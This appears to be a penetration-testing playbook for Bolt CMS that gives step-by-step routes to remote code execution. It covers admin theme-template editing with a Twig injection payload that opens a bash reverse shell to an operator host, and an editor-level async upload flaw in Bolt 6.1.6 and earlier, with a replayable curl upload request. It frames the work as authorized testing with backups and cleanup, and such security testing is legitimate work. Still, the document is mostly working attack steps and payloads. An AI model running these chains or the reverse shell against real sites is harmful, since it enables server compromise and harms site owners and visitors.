# Bolt CMS Field Playbook

Target surface: Bolt CMS (Twig-based), back end under `/bolt` by default (configurable prefix).

## Code execution through theme template editing

**When to use:** You hold Bolt administrator credentials and can edit the active theme's templates. Success depends on the Bolt/Twig build and the filters/functions the instance exposes — confirm the configuration instead of assuming the payload below is supported.

**Preconditions:**
- Admin session in the Bolt back end (default `/bolt`).
- Ability to reach `Configuration → View Configuration → Main Configuration`, or the legacy route `/bolt/file-edit/config?file=/bolt/config.yaml` where that editor is still enabled.
- Writable theme directory.
- Known active theme name.

**Actions:**
1. Sign in to the back end and open the main configuration (menu path above, or the legacy file-edit route). Record the configured theme name.
2. Open `File management → View & edit templates`, choose the active theme (e.g. `base-2021`), and open a template that is actually rendered, such as `index.twig`. The route resembles `/bolt/file-edit/themes?file=/base-2021/index.twig`.
3. Back up the original template file before editing.
4. Insert an authorized Twig server-side template injection test. If the PHP system callback is exposed via Twig's `filter` filter, the expression below attempts a reverse shell to the operator host:

```
{{ ['bash -c "bash -i >& /dev/tcp/10.10.14.14/4444 0>&1"'] | filter('system') }}
```

5. Save the template.
6. Clear the cache via `Maintenance → Clear the cache`; configuration or template changes may not take effect until the cache is cleared.
7. Request the modified page and confirm the effect.
8. Restore the original template from backup immediately after testing.

**Notes:** Template edits change application files and affect every visitor. Run a benign proof (e.g. a marker string) before any command-execution payload.

## ROLE_EDITOR async upload to template execution (Bolt 6.1.6 and earlier)

**When to use:** You hold an authenticated account with the generic `ROLE_EDITOR` permission and want to confirm whether the async-upload authorization flaw (GHSA-class, authenticated editor RCE) is present. Fixed in Bolt 6.1.7 and in backports of that patch.

**Preconditions (all required):**
- Bolt 6.1.6 or earlier, or a build lacking the location-specific upload permission check.
- Valid editor credentials carrying the generic upload permission.
- `twig` listed in `accept_file_types`.
- Writable active-theme directory.
- An editable ContentType that contains a `templateselect` field.
- Active theme name and, when configured, its `template_directory`.

**Actions:**
1. Open a normal file/image upload widget available to the editor. Capture the session cookie and the `_csrf_token` generated for `upload`.
2. Create an inert template file, for example `poc.twig`, containing:

```
BOLT-TWIG-{{ 7 * 7 }}
```

3. Replay the multipart upload, redirecting the destination to the theme location. The backend prefix defaults to `/bolt` but is configurable:

```
curl -sS -b cookies.txt \
-F "_csrf_token=$TOKEN" \
-F "file=@poc.twig;type=text/plain" \
'https://target.example/bolt/async/upload?location=themes&path=base-2021'
```

4. Edit a permitted record, select `poc.twig` in its template-select field, save the record.
5. Request or preview the public record. A response containing `BOLT-TWIG-49` proves controlled template evaluation.
6. Only after that confirmation, escalate to an authorized payload from your Twig SSTI test set.
7. Restore the record's original template selection and delete the uploaded file.

**Version note:** The vulnerable controller validated the upload CSRF token, constrained `path` to the selected location, and applied extension/size rules, but did not authorize the caller for the requested location. An invalid-token or disallowed-extension error therefore proves nothing.

**Retest on patched builds:** Re-run with a valid token and an inert, extension-allowed file. Bolt 6.1.7+ (or backport) must reject an editor lacking `managefiles:themes` before any write into the theme.

**Differences from the admin technique above:** This chain needs only editor-level credentials, does not use the template editor UI, and is remediated by the `managefiles:<location>` permission check — not by hiding template editing from admins.

## Quick reference

| Check | Indicator | Meaning |
|---|---|---|
| Active theme | `Configuration → View Configuration → Main Configuration` | Required for both chains |
| Admin template edit | `/bolt/file-edit/themes?file=/base-2021/index.twig` | Admin-only path, still exploitable on unhardened builds |
| Editor upload | `/bolt/async/upload?location=themes&path=base-2021` | Path for editor-level chain, ≤ 6.1.6 |
| Proof of SSTI | `BOLT-TWIG-49` in rendered record | Controlled Twig evaluation confirmed |
| Patched behavior | Reject lacking `managefiles:themes` | 6.1.7+ / backport |
